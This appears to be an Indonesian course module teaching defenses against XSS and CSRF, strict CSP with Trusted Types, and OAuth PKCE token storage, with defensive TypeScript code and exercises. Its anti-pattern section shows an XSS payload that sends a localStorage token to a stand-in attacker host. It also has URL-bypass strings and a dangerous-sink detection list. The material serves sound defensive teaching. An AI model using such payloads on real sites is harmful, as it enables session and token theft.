# F15 · Keamanan web dasar: XSS, CSRF, CSP & autentikasi browser

> **Bagian:** 00 · Fondasi bersama · **Level:** Pemula · **Estimasi:** ±4 jam
>
> **Prasyarat:** [F14 · Kontrak API web: REST, RFC 9457, OpenAPI & CORS](../F14-kontrak-api-web-rest-rfc-9457-openapi-dan-cors/README.md)

Di sisi client, kode yang tampak berjalan mulus di layar QA tetap dapat bocor dalam hitungan detik bila mengabaikan model ancaman browser. Cukup satu kolom ulasan pelanggan yang disisipi markup berbahaya lalu masuk ke `innerHTML`, atau cukup satu tautan pancingan eksternal menuju endpoint transfer yang tidak memeriksa origin request, seluruh sesi pengguna langsung dikuasai pihak luar. Modul ini membahas tiga pilar pertahanan aplikasi web modern—mencegah **[XSS](../../05-lampiran/glosarium.md#xss)**, memblokir **[CSRF](../../05-lampiran/glosarium.md#csrf)**, serta menegakkan **[CSP](../../05-lampiran/glosarium.md#csp)** dan **[Trusted Types](../../05-lampiran/glosarium.md#trusted-types)**—kemudian mempraktikkan alur **[OAuth 2.0](../../05-lampiran/glosarium.md#oauth-2)** Authorization Code + **[PKCE](../../05-lampiran/glosarium.md#pkce)** dan desain penyimpanan token yang aman antara SPA dan pola **[BFF](../../05-lampiran/glosarium.md#bff)**.

## Tujuan pembelajaran

Setelah menyelesaikan modul ini, Anda dapat:

1. Membedakan tiga varian vektor XSS (Stored, Reflected, dan DOM XSS), menjelaskan bahaya DOM sink seperti `innerHTML` dan skema `javascript:`, serta menerapkan HTML escaping dan allowlist protokol URL secara defensif.
2. Merancang pertahanan CSRF berlapis memakai atribut **[`HttpOnly` cookie](../../05-lampiran/glosarium.md#httponly-cookie)**, kebijakan **[`SameSite` cookie](../../05-lampiran/glosarium.md#samesite-cookie)**, pemeriksaan header `Sec-Fetch-Site` serta `Origin`, dan pencocokan token dalam waktu konstan.
3. Menyusun header `Content-Security-Policy` ketat berbasis nonce acak per request, `'strict-dynamic'`, `object-src 'none'`, `frame-ancestors 'none'`, dan `require-trusted-types-for 'script'`.
4. Mengimplementasikan alur OAuth 2.0 Authorization Code + PKCE (`S256`) lengkap dengan validasi parameter `state`, serta menilai trade-off keamanan penyimpanan token di Web Storage versus arsitektur BFF.

## Konsep

### Masalah yang diselesaikan

Kesalahan paling mahal di frontend jarang berasal dari algoritma sorting yang lambat; melainkan dari asumsi bahwa seluruh data yang tiba ke DOM itu aman dan semua permintaan HTTP ke endpoint `/api/*` pasti berasal dari klik sah pengguna. Bayangkan sebuah portal admin yang menampilkan nama toko menggunakan `cell.innerHTML = storeName`, sekaligus menyimpan access token jangka panjang ke `localStorage` supaya pengguna tidak sering login ulang. Begitu ada penjual nakal mendaftarkan nama toko berisi payload script, siapa pun admin yang membuka halaman daftar toko langsung mengeksekusi script tersebut di origin resmi aplikasi. Script asing itu hanya butuh dua baris kode untuk membaca `localStorage` dan mengirim seluruh token otorisasi keluar domain.

Ancaman kedua bekerja tanpa perlu menyuntikkan satu baris JavaScript pun ke aplikasi Anda: penyerang menjebak pengguna yang sedang login agar membuka halaman web eksternal yang menyembunyikan form HTML tersembunyi ke `POST /api/bank/transfer`. Karena browser secara historis melampirkan cookie sesi secara otomatis ke domain tujuan request, server akan mengira perintah transfer tersebut asli dari pengguna bila server tidak memeriksa header origin dan token anti-CSRF. Modul ini membangun pengaman teknis yang menutup kedua kelas serangan tersebut secara sistematis.

### Model ancaman XSS & pertahanan DOM sink (`escapeHtml` + allowlist URL)

Cross-Site Scripting (**[XSS](../../05-lampiran/glosarium.md#xss)**) terjadi ketika masukan tidak tepercaya ditafsirkan oleh browser sebagai kode HTML atau JavaScript aktif di dalam origin aplikasi Anda. Berdasarkan sumber datangnya payload berbahaya, ancaman ini terbagi menjadi tiga jalur utama:

| Varian XSS | Jalur masuk payload | Contoh skenario nyata | Garis pertahanan utama |
|---|---|---|---|
| Stored XSS | Tersimpan permanen di server lalu dikirim ulang ke semua pengunjung | Kolom bio profil, catatan pesanan, atau judul tiket | Escape output di server & gunakan `textContent` bukan `innerHTML` |
| Reflected XSS | Dikirim di URL query string lalu dipantulkan balik di HTML respons | Halaman hasil pencarian `?q=<script>...` | Encoding kontekstual di template HTML server |
| DOM XSS | Diolah langsung di client dari sumber `location.search` atau `postMessage` ke sink berbahaya | Mengisi `el.innerHTML` atau `a.href` tanpa validasi | Hapus DOM sink mentah, aktifkan Trusted Types & allowlist URL |

Ketika wajib menampilkan teks dari pengguna ke fragmen HTML, karakter khusus (`&`, `<`, `>`, `"`, `'`, `/`) harus di-escape agar berubah menjadi entitas teks biasa dan tidak menciptakan tag atau atribut baru. Akan tetapi HTML escaping saja belum cukup bila teks masukan ditaruh pada atribut `href` atau `src`: string `javascript:alert(1)` tidak mengandung kurung sudut `<` maupun `>`, namun tetap mengeksekusi script saat diklik! Selain itu, penyerang sering menyisipkan karakter kontrol seperti tab atau newline di tengah skema (`jav\tascript:`), atau mengirim URL protocol-relative (`//evil.test` dan `/\evil.test`) guna mengelabui pengecekan prefix sederhana.

Solusi paling aman untuk URL adalah menerapkan **allowlist protokol ketat**: bersihkan seluruh karakter kontrol ASCII, hanya izinkan path internal yang diawali `/` tunggal (bukan `//` atau `/\`), dan untuk URL absolut pastikan lewat parser `URL` bahwa protokolnya hanya `https:` atau `http:`. Perhatikan implementasi lengkap beserta auditor pola sink DOM berbahaya pada `kode/src/xss-defense.ts`:

```typescript
// File: src/xss-defense.ts
const HTML_ESCAPE_MAP: Readonly<Record<string, string>> = {
  '&': '&amp;',
  '<': '&lt;',
  '>': '&gt;',
  '"': '&quot;',
  "'": '&#39;',
  '/': '&#x2F;',
};

export function escapeHtml(raw: string): string {
  return raw.replace(/[&<>"'/]/g, (ch) => HTML_ESCAPE_MAP[ch] ?? ch);
}

export function sanitizeSafeUrl(rawUrl: string): string {
  const cleaned = rawUrl.replace(/[\u0000-\u001F\u007F]/g, '').trim();
  if (cleaned.length === 0) {
    return '#';
  }
  if (cleaned.startsWith('/') && !/^\/[\\/]/.test(cleaned)) {
    return cleaned;
  }

  let parsed: URL;
  try {
    parsed = new URL(cleaned);
  } catch {
    return '#';
  }

  if (parsed.protocol === 'https:' || parsed.protocol === 'http:') {
    return parsed.href;
  }
  return '#';
}

const UNSAFE_SINK_PATTERNS: ReadonlyArray<{ readonly label: string; readonly regex: RegExp }> = [
  { label: 'innerHTML assignment', regex: /\.innerHTML\s*=/ },
  { label: 'outerHTML assignment', regex: /\.outerHTML\s*=/ },
  { label: 'insertAdjacentHTML', regex: /\.insertAdjacentHTML\s*\(/ },
  { label: 'document.write', regex: /document\.write(?:ln)?\s*\(/ },
  { label: 'eval / new Function', regex: /\beval\s*\(|new\s+Function\s*\(/ },
];

export function auditUnsafeDomPatterns(sourceCode: string): string[] {
  return UNSAFE_SINK_PATTERNS.filter((rule) => rule.regex.test(sourceCode)).map(
    (rule) => rule.label,
  );
}
```

### CSRF & pertahanan berlapis (`SameSite` cookie, `Sec-Fetch-Site`, `Origin`, dan `timingSafeEqual`)

Cross-Site Request Forgery (**[CSRF](../../05-lampiran/glosarium.md#csrf)**) mengeksploitasi fakta bahwa browser mengirimkan cookie kredensial secara otomatis setiap kali permintaan HTTP mengarah ke domain pemilik cookie tersebut. Pertahanan modern tidak boleh mengandalkan satu lapisan saja, melainkan menerapkan prinsip **defense in depth**:

1. **Kunci cookie sesi di server:** Tetapkan atribut `HttpOnly` (menutup akses dari `document.cookie` bila terjadi XSS), `Secure` (wajib HTTPS), dan kebijakan **[`SameSite` cookie](../../05-lampiran/glosarium.md#samesite-cookie)**:
   - `SameSite=Lax` (default browser modern): cookie tetap ikut saat pengguna mengklik tautan masuk navigasi `GET` dari luar, namun diblokir untuk permintaan `POST`/mutasi lintas situs dari form atau iframe eksternal.
   - `SameSite=Strict`: cookie sama sekali tidak pernah dikirim pada navigasi dari situs eksternal—ideal untuk konsol transfer keuangan bernilai tinggi meski pengguna yang membuka link dari email harus login ulang atau diarahkan ke beranda lebih dulu.
   - `SameSite=None; Secure`: mengizinkan pengiriman lintas situs, hanya dipakai pada skenario tertanam khusus (misalnya widget pembayaran pihak ketiga) dan wajib disertai proteksi token CSRF tambahan.
2. **Periksa Fetch Metadata & Origin di server:** Pada setiap method pengubah state (`POST`, `PUT`, `PATCH`, `DELETE`), tolak langsung jika header `Sec-Fetch-Site` bernilai `'cross-site'` atau jika header `Origin` tidak cocok persis dengan origin resmi aplikasi.
3. **Wajibkan pencocokan token CSRF dalam waktu konstan:** Bandingkan token pada header custom (misalnya `X-CSRF-Token`) dengan cookie atau sesi server memakai `timingSafeEqual` di atas hash SHA-256 berpanjang seragam. Menggunakan hash berpanjang tetap sebelum `timingSafeEqual` mencegah kebocoran informasi panjang token maupun perbedaan byte awal lewat pengukuran waktu respons.

### Content Security Policy (CSP) & Trusted Types sebagai sabuk pengaman akhir

Meskipun seluruh tim frontend sudah menghindari `innerHTML`, ketergantungan pihak ketiga (bundle npm analitik atau widget eksternal) tetap berpotensi membawa celah DOM XSS tersembunyi. Di sinilah **[Content Security Policy (CSP)](../../05-lampiran/glosarium.md#csp)** dan **[Trusted Types](../../05-lampiran/glosarium.md#trusted-types)** berperan sebagai sabuk pengaman tingkat browser:

- **`script-src 'self' 'nonce-<acak>' 'strict-dynamic'`:** Membatasi eksekusi script hanya pada tag `<script>` yang membawa atribut nonce acak kriptografis berdurasi satu request (`randomBytes(16).toString('base64')`). Pada browser CSP Level 3 modern, `'strict-dynamic'` membuat `'self'` diabaikan dan memungkinkan skrip ber-nonce memuat modul anaknya secara sah, sementara `'self'` tetap dipertahankan sebagai fallback untuk browser lama tanpa membuka celah `unsafe-inline` maupun `unsafe-eval`.
- **`object-src 'none'`, `base-uri 'none'`, dan `frame-ancestors 'none'`:** Menutup penyisipan plugin lawas, pembajakan base URL untuk skrip relatif, serta serangan clickjacking melalui iframe tersembunyi.
- **`require-trusted-types-for 'script'`:** Menginstruksikan browser modern agar langsung memblokir assignment string mentah (`string`) ke DOM sink berisiko seperti `innerHTML`, `script.src`, atau `document.write` kecuali string itu dibungkus melalui kebijakan sanitasi `TrustedHTML`/`TrustedScriptURL` resmi yang diaudit oleh tim keamanan.

Amati implementasi pembentukan header CSP, cookie sesi, serta verifikator CSRF berlapis di `kode/src/csp-and-csrf.ts`:

```typescript
// File: src/csp-and-csrf.ts
import { createHash, randomBytes, timingSafeEqual } from 'node:crypto';

export type CookieSameSite = 'Strict' | 'Lax' | 'None';

export function generateCspNonce(): string {
  return randomBytes(16).toString('base64');
}

export function buildStrictCspHeader({
  nonce,
  enableTrustedTypes = true,
  reportUri,
}: {
  readonly nonce: string;
  readonly enableTrustedTypes?: boolean;
  readonly reportUri?: string;
}): string {
  if (!/^[A-Za-z0-9+/=]{16,}$/.test(nonce)) {
    throw new RangeError('Nonce CSP wajib string base64 minimal 16 karakter.');
  }

  const directives = [
    "default-src 'self'",
    "base-uri 'none'",
    "object-src 'none'",
    "frame-ancestors 'none'",
    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'`,
    "style-src 'self'",
    "img-src 'self' https:",
    "connect-src 'self'",
  ];

  if (enableTrustedTypes) {
    directives.push("require-trusted-types-for 'script'");
  }
  if (reportUri !== undefined) {
    if (!/^\/[^\s;]*$/.test(reportUri)) {
      throw new RangeError('reportUri wajib path relatif diawali / tanpa spasi atau titik koma.');
    }
    directives.push(`report-uri ${reportUri}`);
  }

  return directives.join('; ');
}

export function buildSessionCookieHeader({
  name,
  value,
  maxAgeSeconds = 3600,
  sameSite = 'Lax',
}: {
  readonly name: string;
  readonly value: string;
  readonly maxAgeSeconds?: number;
  readonly sameSite?: CookieSameSite;
}): string {
  if (!/^[A-Za-z0-9_-]+$/.test(name)) {
    throw new TypeError('Nama cookie mengandung karakter ilegal.');
  }
  if (/[\r\n;\s]/.test(value) || value.length === 0) {
    throw new TypeError('Nilai cookie tidak boleh kosong atau mengandung spasi/newline/semicolon.');
  }
  if (!Number.isInteger(maxAgeSeconds) || maxAgeSeconds <= 0) {
    throw new RangeError('maxAgeSeconds wajib bilangan bulat > 0.');
  }

  return `${name}=${value}; Path=/; Max-Age=${maxAgeSeconds}; HttpOnly; Secure; SameSite=${sameSite}`;
}

function constantTimeEquals(a: string, b: string): boolean {
  const hashA = createHash('sha256').update(a).digest();
  const hashB = createHash('sha256').update(b).digest();
  return timingSafeEqual(hashA, hashB);
}

export function verifyCsrfProtection({
  method,
  origin,
  expectedOrigin,
  secFetchSite,
  cookieToken,
  headerToken,
}: {
  readonly method: string;
  readonly origin: string | undefined;
  readonly expectedOrigin: string;
  readonly secFetchSite?: string;
  readonly cookieToken: string | undefined;
  readonly headerToken: string | undefined;
}): { readonly ok: boolean; readonly reason: string | null } {
  const upperMethod = method.toUpperCase();
  if (upperMethod === 'GET' || upperMethod === 'HEAD' || upperMethod === 'OPTIONS') {
    return { ok: true, reason: null };
  }

  if (secFetchSite === 'cross-site') {
    return { ok: false, reason: 'Ditolak oleh header Sec-Fetch-Site: cross-site.' };
  }
  if (origin === undefined || origin !== expectedOrigin) {
    return { ok: false, reason: 'Header Origin tidak cocok dengan origin aplikasi resmi.' };
  }
  if (
    typeof cookieToken !== 'string' ||
    typeof headerToken !== 'string' ||
    cookieToken.length < 16 ||
    !constantTimeEquals(cookieToken, headerToken)
  ) {
    return { ok: false, reason: 'Token CSRF header tidak cocok dengan cookie sesi.' };
  }

  return { ok: true, reason: null };
}
```

### OAuth 2.0 Authorization Code + PKCE & trade-off penyimpanan token vs BFF

Saat mengintegrasikan login tunggal (SSO) memakai **[OAuth 2.0](../../05-lampiran/glosarium.md#oauth-2)** atau OpenID Connect, aplikasi frontend modern dilarang keras memakai Implicit Flow lama (yang menaruh token mentah langsung pada URL hash `#access_token=...` sehingga bocor lewat histori browser atau header Referer). Standar OAuth 2.0 Security Best Current Practice mewajibkan alur **Authorization Code + [PKCE](../../05-lampiran/glosarium.md#pkce)** dengan metode hash **`S256`**:

```mermaid
sequenceDiagram
    participant B as Browser / Client
    participant BFF as Server BFF
    participant IdP as Identity Provider

    B->>BFF: Klik Login (inisiasi sesi)
    BFF->>BFF: Buat code_verifier + state acak dan hash S256
    BFF-->>B: Redirect 302 ke /authorize beserta code_challenge & state
    B->>IdP: Login pengguna dan persetujuan akses
    IdP-->>B: Redirect balik ke /callback?code=...&state=...
    B->>BFF: Teruskan parameter code & state
    BFF->>BFF: Validasi kecocokan state anti-CSRF login
    BFF->>IdP: POST /token (kirim code + code_verifier + client_secret)
    IdP->>IdP: Verifikasi SHA256(verifier) == challenge
    IdP-->>BFF: Kembalikan access_token & refresh_token
    BFF-->>B: Tetapkan cookie sesi HttpOnly Secure SameSite=Lax
```

Di mana sebaiknya token disimpan setelah alur otorisasi selesai? Berikut matriks pertimbangan arsitektur untuk tim frontend:

| Opsi penyimpanan | Bisa dibaca oleh XSS? | Rentan CSRF? | Rekomendasi production |
|---|---|---|---|
| `localStorage` | Ya, seluruh origin script dapat membaca langsung | Tidak (harus dilampirkan manual) | **Dilarang keras** untuk access maupun refresh token sensitif |
| `sessionStorage` | Ya, tetap terbaca penuh oleh skrip XSS selama tab terbuka | Tidak | **Dilarang keras** untuk kredensial autentikasi |
| Memori closure SPA + refresh `HttpOnly` cookie | Access token sulit dicuri kecuali closure dibongkar lewat prototype tampering | Endpoint refresh wajib memakai proteksi `Origin` + `SameSite` | Layak bila SPA berdiri statis murni tanpa server BFF |
| Cookie sesi [**BFF**](../../05-lampiran/glosarium.md#bff) (`HttpOnly; Secure; SameSite=Lax`) | **Tidak** — token OAuth tetap tinggal di sisi server BFF dan tidak pernah menyentuh JS browser | Terlindungi oleh kombinasi `SameSite`, `Origin`, dan CSRF token | **Pilihan paling aman dan direkomendasikan** untuk sistem enterprise & e-commerce |

Lihat kode pembangkitan PKCE `S256` menggunakan Web Crypto API (`crypto.subtle.digest`), validasi ketat RFC 7636 untuk `code_verifier`, penegakan HTTPS pada endpoint maupun `redirect_uri`, serta evaluator mode storage di `kode/src/pkce-oauth.ts`:

```typescript
// File: src/pkce-oauth.ts
import { createHash, timingSafeEqual } from 'node:crypto';

export type AuthTokenStorageMode =
  | 'localStorage'
  | 'sessionStorage'
  | 'in-memory-plus-httponly-refresh'
  | 'bff-httponly-cookie';

export interface PkcePair {
  readonly codeVerifier: string;
  readonly codeChallenge: string;
  readonly codeChallengeMethod: 'S256';
  readonly state: string;
}

function toBase64Url(bytes: Uint8Array): string {
  return Buffer.from(bytes).toString('base64url');
}

export async function computeCodeChallengeS256(codeVerifier: string): Promise<string> {
  if (!/^[A-Za-z0-9\-._~]{43,128}$/.test(codeVerifier)) {
    throw new RangeError(
      'RFC 7636 mewajibkan code_verifier 43..128 karakter unreserved [A-Za-z0-9-._~].',
    );
  }
  const encoded = new TextEncoder().encode(codeVerifier);
  const digest = await globalThis.crypto.subtle.digest('SHA-256', encoded);
  return toBase64Url(new Uint8Array(digest));
}

export async function generatePkcePair(): Promise<PkcePair> {
  const verifierBytes = new Uint8Array(32);
  const stateBytes = new Uint8Array(24);
  globalThis.crypto.getRandomValues(verifierBytes);
  globalThis.crypto.getRandomValues(stateBytes);

  const codeVerifier = toBase64Url(verifierBytes);
  const codeChallenge = await computeCodeChallengeS256(codeVerifier);
  const state = toBase64Url(stateBytes);

  return {
    codeVerifier,
    codeChallenge,
    codeChallengeMethod: 'S256',
    state,
  };
}

export async function verifyPkceChallenge(
  codeVerifier: string,
  expectedChallenge: string,
): Promise<boolean> {
  const actualChallenge = await computeCodeChallengeS256(codeVerifier);
  const actualHash = createHash('sha256').update(actualChallenge).digest();
  const expectedHash = createHash('sha256').update(expectedChallenge).digest();
  return timingSafeEqual(actualHash, expectedHash);
}

export function buildAuthorizationUrl({
  authorizeEndpoint,
  clientId,
  redirectUri,
  scope,
  codeChallenge,
  state,
}: {
  readonly authorizeEndpoint: string;
  readonly clientId: string;
  readonly redirectUri: string;
  readonly scope: string;
  readonly codeChallenge: string;
  readonly state: string;
}): string {
  const url = new URL(authorizeEndpoint);
  if (url.protocol !== 'https:' && url.hostname !== 'localhost' && url.hostname !== '127.0.0.1') {
    throw new Error('OAuth Authorization Endpoint wajib memakai HTTPS pada non-localhost.');
  }
  const callbackUrl = new URL(redirectUri);
  if (
    callbackUrl.protocol !== 'https:' &&
    callbackUrl.hostname !== 'localhost' &&
    callbackUrl.hostname !== '127.0.0.1'
  ) {
    throw new Error('redirect_uri OAuth wajib memakai HTTPS pada non-localhost.');
  }
  url.searchParams.set('response_type', 'code');
  url.searchParams.set('client_id', clientId);
  url.searchParams.set('redirect_uri', redirectUri);
  url.searchParams.set('scope', scope);
  url.searchParams.set('code_challenge', codeChallenge);
  url.searchParams.set('code_challenge_method', 'S256');
  url.searchParams.set('state', state);
  return url.toString();
}

export function evaluateAuthStorageChoice(mode: AuthTokenStorageMode): {
  readonly allowed: boolean;
  readonly summary: string;
} {
  switch (mode) {
    case 'localStorage':
    case 'sessionStorage':
      return {
        allowed: false,
        summary: 'Ditolak: script XSS apa pun di halaman dapat membaca token langsung dari Web Storage.',
      };
    case 'in-memory-plus-httponly-refresh':
      return {
        allowed: true,
        summary: 'Layak untuk SPA tanpa BFF penuh: access token hidup di closure memori, refresh token dikunci di cookie HttpOnly.',
      };
    case 'bff-httponly-cookie':
      return {
        allowed: true,
        summary: 'Paling aman: seluruh OAuth token tersimpan di server BFF sementara browser hanya memegang cookie sesi HttpOnly SameSite.',
      };
  }
}
```

## Praktik

Project contoh `kode/` modul F15 berisi fungsi sanitasi XSS, pembentuk header CSP ketat dan `Set-Cookie`, verifier CSRF waktu konstan, pembangkit serta verifier PKCE `S256` nyata berbasis Web Crypto API, demo CLI `src/demo.ts`, dan suite test TypeScript 7.0 + Node.js 26.

### Langkah 1 · Telusuri skrip demonstrasi & pertahanan kriptografis di `kode/src/demo.ts`

Buka `kode/src/demo.ts` lalu perhatikan bagaimana semua lapisan bekerja berurutan: men-escape payload HTML berbahaya, men-sanitize URL eksternal, membangkitkan nonce acak untuk header CSP dengan `require-trusted-types-for 'script'`, mengecek permintaan `POST` antar-origin, serta membangun URL otorisasi OAuth 2.0 beserta pembuktian hash `S256` antara `codeVerifier` dan `codeChallenge`.

### Langkah 2 · Jalankan instalasi paket, demo CLI, dan pengecekan tipe

Masuk ke folder `kode/` modul F15 dan eksekusi skrip demo serta pemeriksaan TypeScript strict:

```powershell
Set-Location .\00-fondasi\F15-keamanan-web-dasar-xss-csrf-csp-dan-autentikasi-browser\kode
pnpm install
pnpm start
pnpm run typecheck
```

Amati output terminal yang menampilkan hasil escape karakter HTML, penolakan `javascript:alert(1)` menjadi `'#'`, string header CSP lengkap dengan `nonce` Base64 dan `Trusted Types`, header `Set-Cookie` berflag `HttpOnly; Secure; SameSite=Lax`, status pengecekan CSRF, serta `PKCE verified: true`.

### Langkah 3 · Eksekusi suite unit & crypto test beserta skrip verifikasi `uji.ps1`

```powershell
pnpm test
pwsh -NoProfile -File .\uji.ps1
```

Hasil yang diharapkan: seluruh test di `kode/` dan `solusi/latihan-1..4` lolos dengan penutup:

```text
SEMUA LULUS (6/6 pemeriksaan Modul F15).
```

## Konvensi & best practice production

- **Gunakan `textContent` atau auto-escaping framework secara default:** Perlakukan penggunaan `innerHTML`, `dangerouslySetInnerHTML` di React, maupun `bypassSecurityTrustHtml` di Angular sebagai kasus khusus yang wajib melewati audit sanitizer tepercaya dan peninjauan keamanan (security review).
- **Kirim CSP di fase report-only terlebih dahulu bila memigrasikan aplikasi lama:** Pasang header `Content-Security-Policy-Report-Only` selama satu sampai dua sprint di lingkungan staging dan production agar seluruh skrip analitik atau inline pihak ketiga tercatat di endpoint `report-uri` sebelum aturan pemblokiran penuh diaktifkan.
- **Jangan pernah memakai `code_challenge_method=plain` di alur PKCE:** Selalu tetapkan metode `S256` agar pihak yang menguping URL otorisasi tetap tidak dapat menyimpulkan nilai `code_verifier` asli.
- **Pisahkan BFF untuk domain kritis (perbankan, e-commerce, dan admin):** Biarkan Next.js BFF atau API gateway menyimpan `access_token` dan `refresh_token` di sisi server sementara browser hanya menerima session cookie `HttpOnly`, `Secure`, `SameSite=Lax`.
- **Audit dependency pihak ketiga lewat lockfile dan SRI/CSP:** Serangan rantai pasok (supply-chain XSS) dari paket npm yang disusupi sama berbahayanya dengan bug kode sendiri; kombinasikan `pnpm-lock.yaml`, audit CI, dan CSP `connect-src` allowlist untuk mencegah eksfiltrasi data ke domain tak dikenal.

> [!IMPORTANT]
> **Di production:** banyak tim menganggap cookie `HttpOnly` saja sudah kebal terhadap seluruh serangan XSS. Cookie `HttpOnly` hanya mencegah script membaca isi cookie secara langsung (`document.cookie`); apabila skrip XSS tetap berhasil berjalan di halaman Anda, skrip tersebut tetap dapat mengirim `fetch('/api/transfer', { method: 'POST', credentials: 'include' })` dengan memanfaatkan kredensial milik korban yang sedang aktif! Pertahanan XSS yang disiplin (`escapeHtml`, larangan `innerHTML`, URL allowlist, dan CSP ketat) tetap wajib ditegakkan di garis depan.

## Kesalahan umum (anti-pattern)

### 1. Menyisipkan input user ke `innerHTML` dan menyimpan JWT ke `localStorage`

Kebiasaan menyimpan token JWT ke `localStorage` sambil menyusun markup lewat template string yang dipasang ke `innerHTML` adalah kombinasi kerentanan klasik di aplikasi SPA:

```typescript
// File: src/xss-defense.ts (salah)
// Pseudo-code, tidak untuk dijalankan
function brokenRenderNotification(container: HTMLElement, userMessage: string) {
  localStorage.setItem('auth_token', 'jwt_rahasia_panjang');
  container.innerHTML = `<div class="alert">${userMessage}</div>`; // Pintu terbuka pencurian auth_token!
}
```

Akibatnya: setiap skrip berbahaya di `userMessage` (misalnya `<img src=x onerror="fetch('https://attacker.test/?t='+localStorage.getItem('auth_token'))">`) langsung tereksekusi dan mengirimkan token login aktif pengguna ke server penyerang.

Perbaikannya: tampilkan pesan teks memakai `container.textContent = userMessage` (atau escape via `escapeHtml` dan sanitasi URL lewat `sanitizeSafeUrl`), lalu pindahkan kepemilikan token autentikasi ke cookie `HttpOnly` milik BFF seperti dijelaskan di `evaluateAuthStorageChoice`.

### 2. Memeriksa token CSRF dengan operator `===` serta melewatkan validasi parameter `state` saat login OAuth

Mengabaikan verifikasi `state` pada callback `/oauth/callback` membuka serangan login CSRF di mana korban dipaksa masuk ke akun yang dikendalikan penyerang:

```typescript
// File: src/csp-and-csrf.ts (salah)
// Pseudo-code, tidak untuk dijalankan
function brokenAuthVerify(cookieCsrf: string, headerCsrf: string, oauthStateOk: boolean) {
  // Tidak mengecek Sec-Fetch-Site/Origin dan tidak memakai perbandingan waktu konstan
  if (!oauthStateOk) {
    // Sengaja diabaikan supaya alur login terasa "lancar"
  }
  return cookieCsrf === headerCsrf;
}
```

Akibatnya: penyerang dapat menautkan metode pembayaran atau mencatat riwayat pencarian korban ke akun milik penyerang, sekaligus menebak byte token sedikit demi sedikit lewat perbedaan waktu komputasi.

Perbaikannya: wajib verifikasi `state` callback memakai perbandingan waktu konstan sebelum menukar `code` dengan `code_verifier`, periksa `Sec-Fetch-Site` bersama `Origin`, dan jalankan `timingSafeEqual` di atas hash SHA-256 seperti pada `verifyCsrfProtection` di `kode/src/csp-and-csrf.ts`.

> [!WARNING]
> **Jebakan:** memanggil `timingSafeEqual(Buffer.from(a), Buffer.from(b))` secara langsung tanpa menyamakan panjang buffer akan langsung melempar `RangeError: Input buffers must have the same byte length` saat panjang header penyerang berbeda dari token server! Selalu hash kedua string menjadi digest SHA-256 berpanjang tetap 32 byte lebih dahulu sebelum memanggil `timingSafeEqual`.

## Di dunia nyata

- **Portal perbankan korporat (FinCore):** Tim memindahkan penyimpanan token OpenID Connect dari `localStorage` ke server BFF di belakang cookie `HttpOnly; Secure; SameSite=Strict`, lalu melampirkan nonce CSP per request serta header `Sec-Fetch-Site` check di setiap endpoint transfer dana.
- **Lokapasar transaksi harian (NusaMarket):** Halaman detail toko memblokir `innerHTML` lewat aturan linter internal serta memvalidasi seluruh tautan eksternal profil penjual melalui allowlist `https:`/`http:` sebelum di-render pada komponen tautan bio.
- **Sistem reservasi layanan publik (AntreRapi):** Integrasi SSO nasional memakai alur OAuth 2.0 Authorization Code + PKCE `S256` yang memvalidasi `state` callback dan memutar ulang session token tunggal agar tidak rentan terhadap login CSRF maupun pencurian `authorization code`.

## Latihan

Setiap latihan di bawah dilengkapi implementasi referensi dan unit test TypeScript 7.0 + Node.js 26 pada `solusi/latihan-1` hingga `solusi/latihan-4`. Kerjakan secara mandiri sebelum membuka kunci solusi.

1. **[Dasar] Sanitasi HTML & Allowlist URL Anti-XSS (`solusi/latihan-1`)**: tulis `escapeHtmlText` dan `sanitizeLinkHref` pada `src/xss-guard.ts` yang menghapus karakter kontrol ASCII, hanya mengizinkan `https:`, `http:`, serta path `/` tunggal (menolak `//`, `/\`, `javascript:`, `data:`).
   - *Kriteria selesai:* `tsc --noEmit` dan `node --test` di `solusi/latihan-1` membuktikan semua payload bypass karakter kontrol dan protocol-relative URL terblokir menjadi `'#'`.
2. **[Menengah] Verifikator CSRF Berlapis & Pembangun Cookie Sesi (`solusi/latihan-2`)**: implementasikan `buildSessionCookieHeader` dan `verifyCsrfProtection` di `src/csrf-guard.ts` yang menolak injeksi karakter `;`/spasi/newline pada cookie serta menegakkan `Sec-Fetch-Site`, `Origin`, dan `timingSafeEqual` untuk request non-aman.
   - *Kriteria selesai:* test `solusi/latihan-2` memastikan request `GET` diizinkan sementara `POST` `cross-site` atau dengan token tidak cocok ditolak presisi.
3. **[Menengah] Auditor Kebijakan Content Security Policy (`solusi/latihan-3`)**: bangun `auditCspHeader(headerValue)` pada `src/csp-auditor.ts` dengan aturan fallback `script-src -> default-src` yang menolak `'unsafe-inline'`, `'unsafe-eval'`, wildcard `*`, serta mewajibkan `object-src 'none'` dan `frame-ancestors 'none'` atau `'self'`.
   - *Kriteria selesai:* test `solusi/latihan-3` mendeteksi seluruh daftar pelanggaran pada CSP longgar dan meluluskan header CSP ketat.
4. **[Tantangan] Siklus Penuh OAuth 2.0 PKCE `S256` & Replay Guard (`solusi/latihan-4`)**: rancang `createAuthorizationServer()` di `src/pkce-flow.ts` yang menerbitkan `code` hanya untuk metode `S256` + `state` minimal 16 karakter, menolak ketidakcocokan `state` (login CSRF), menjamin satu kali pakai untuk `code`, serta memverifikasi digest `SHA-256` terhadap `code_verifier`.
   - *Kriteria selesai:* seluruh 4 skenario (login CSRF ditolak, penukaran sah menghasilkan cookie BFF `HttpOnly`, replay `code` ditolak, dan verifier salah ditolak) lulus di `solusi/latihan-4`.

## Ringkasan

- Cegah **XSS** di garis depan dengan menghindari DOM sink mentah (`innerHTML`, `document.write`, `eval`), meng-escape keluaran teks, dan memvalidasi URL memakai allowlist protokol (`https:`, `http:`, dan path `/` tunggal bebas `//` maupun `/\`).
- Tutup celah **CSRF** secara berlapis lewat cookie sesi `HttpOnly; Secure; SameSite`, pemeriksaan header `Sec-Fetch-Site` bersama `Origin`, dan komparasi token waktu konstan memakai `timingSafeEqual`.
- Gunakan **CSP** berbasis nonce unik + `'strict-dynamic'` + `object-src 'none'` + `frame-ancestors 'none'` beserta **Trusted Types** sebagai sabuk pengaman akhir terhadap eksekusi script tak dikenal di browser.
- Selalu pilih alur **OAuth 2.0 Authorization Code + PKCE (`S256`)** beserta verifikasi `state`, dan hindari menyimpan kredensial sensitif di `localStorage` atau `sessionStorage` dengan memprioritaskan arsitektur **BFF (`HttpOnly` cookie)**.

## Referensi resmi

- [OWASP · Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
